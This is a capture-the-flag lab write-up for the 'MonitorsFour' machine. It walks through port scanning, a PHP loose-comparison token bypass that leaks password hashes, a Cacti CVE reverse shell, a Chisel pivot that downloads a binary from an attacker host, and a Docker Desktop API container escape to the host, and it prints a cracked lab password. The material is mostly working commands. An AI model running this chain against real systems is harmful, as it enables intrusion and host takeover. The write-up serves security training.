### 1. Port enumeration

We start with a basic port scan against the target machine to identify exposed services and possible attack vectors.

```bash
nmap -p- --open -Pn -sS -n --min-rate 5000 10.10.11.98 -vvv

PORT     STATE SERVICE REASON
80/tcp   open  http    syn-ack ttl 127
5985/tcp open  wsman   syn-ack ttl 127
```

After identifying the open ports, we run an advanced scan with Nmap's NSE scripts:

```bash
nmap -p80,5985 -Pn -sSVC -n --min-rate 5000 10.10.11.98 -vvv -oN tcp_scan

PORT     STATE SERVICE VERSION
80/tcp   open  http    nginx
|_http-title: Did not follow redirect to http://monitorsfour.htb/
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

The web page contains a domain, which we add to `/etc/hosts`.

### 2. Identifying the vulnerability

While analyzing the web application we identified an endpoint accessible via the `token` parameter:

```bash
GET /user?token=<value>
```

The system uses this parameter to authorize access to sensitive user information. Sending requests without the parameter returns:

```bash
curl http://monitorsfour.htb/user
{"error":"Missing token parameter"}
```

#### PHP Loose Comparison

Testing specially formatted numeric values in the `token` parameter (such as `0e12345`, `0e0` or `00`), the server responded with a valid JSON structure, meaning the token was incorrectly accepted. This behavior is consistent with a **PHP loose comparison (`==`)**, where strings of the form `0eXXXX` are interpreted as `0`.

```bash
curl -s "http://monitorsfour.htb/user?token=0" | jq
```

<img src="/budahacksecurity/uploads/md_images/monitorsfour/m1.png" style="max-width:100%; border-radius:8px;">

The response returns a list of users along with their password hashes. During cracking, **only the administrator's password could be recovered**:

```json
{
  "id": 2,
  "username": "admin",
  "email": "admin@monitorsfour.htb",
  "password": "56b32eb43e6f15395f6c46c1c9e1cd36",
  "role": "super user",
  "name": "Marcus Higgins",
  "position": "System Administrator"
}
```

### 3. Infrastructure enumeration

After authenticating in the **MonitorsFour** admin panel, we identified the `/admin/changelog` endpoint. The changelog (16 May 2025 – v1.7) states the infrastructure was **migrated to Windows** and that the web services were deployed in **Docker containers using Docker Desktop 4.44.2**.

This is relevant from a security standpoint, since certain Docker Desktop versions have had **privilege escalation and container escape vulnerabilities** that allow elevating privileges from a container to the Windows host.

### 4. Subdomain enumeration

```bash
ffuf -c -ic -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://monitorsfour.htb -H "Host: FUZZ.monitorsfour.htb" -fs 138

cacti  [Status: 302, Size: 0]
```

The `cacti` subdomain hosts a **Cacti** instance, a network and system monitoring platform.

<img src="/budahacksecurity/uploads/md_images/monitorsfour/c1.png" style="max-width:100%; border-radius:8px;">

Trying the administrator credentials against Cacti, we gain access:

```
Username: marcus
Password: wonderful1
```

### 5. Exploitation (Cacti)

We clone the repository with the PoC for the Cacti vulnerability:

```bash
git clone https://github.com/TheCyberGeek/CVE-2025-24367-Cacti-PoC
cd CVE-2025-24367-Cacti-PoC
```

We start a listener on the attacker machine:

```bash
nc -lvnp 4444
```

We run the payload against the vulnerable Cacti service. Once sent, the server executes the command remotely and a reverse shell is established:

```bash
www-data@821fbd6a43fa:/home/marcus$ cat user.txt
```

The `marcus` home directory is readable by `www-data`, which lets us read the user flag directly.

### 6. Container escape — Docker Desktop (CVE-2025-9074)

A vulnerable version of **Docker Desktop (< 4.44.3)** was identified, which insecurely exposes the **Docker Engine API** on port **2375** without authentication. This allows creating privileged containers and running commands as **root** on the host (RCE + container escape).

Exploit repository: `https://github.com/PtechAmanja/CVE-2025-9074-Docker-Desktop-Container-Escape`

#### Initial enumeration

From the compromised container we inspect the DNS configuration to find the host gateway:

```bash
cat /etc/resolv.conf
# ExtServers: [host(192.168.65.7)]
```

The IP **192.168.65.7** is Docker Desktop's internal host/gateway, not directly reachable without pivoting.

#### Pivoting with Chisel (SOCKS5)

On the attacker machine we serve and start Chisel:

```bash
python3 -m http.server
./chisel server --reverse -p <PORT>
```

On the victim we download and connect the client:

```bash
curl -LO http://<ATTACKER_IP>:<PORT>/chisel
chmod +x chisel
./chisel client 10.10.14.226:<PORT> R:socks
```

This creates a local SOCKS5 proxy on `127.0.0.1:1080`. We configure ProxyChains:

```ini
socks5 127.0.0.1 1080
```

#### Discovering the Docker Engine API

```bash
proxychains nmap -sT -Pn -n 192.168.65.7

PORT     STATE SERVICE
2375/tcp open  docker
```

Port **2375** exposes the Docker Engine API without authentication.

#### Exploitation (RCE)

```bash
proxychains python3 exploit_docker.py -u http://192.168.65.7:2375 -m cmd -c "whoami"
[+] Output:
root
```

Command execution as **root** on the host is confirmed.

#### Reverse shell and host escape

```bash
proxychains nc -lvnp 9001
proxychains python3 exploit_docker.py -u http://192.168.65.7:2375 -m reverse -l 10.10.14.226 -p 9001
[+] Host root → /hostfs
```

The exploit mounts the host filesystem at `/hostfs`. We access the administrator's desktop:

```bash
ls /hostfs/mnt/host/c/Users/Administrator/Desktop
desktop.ini
root.txt
```

We gain full access to the Docker Desktop host with **root** privileges, completing the MonitorsFour machine.
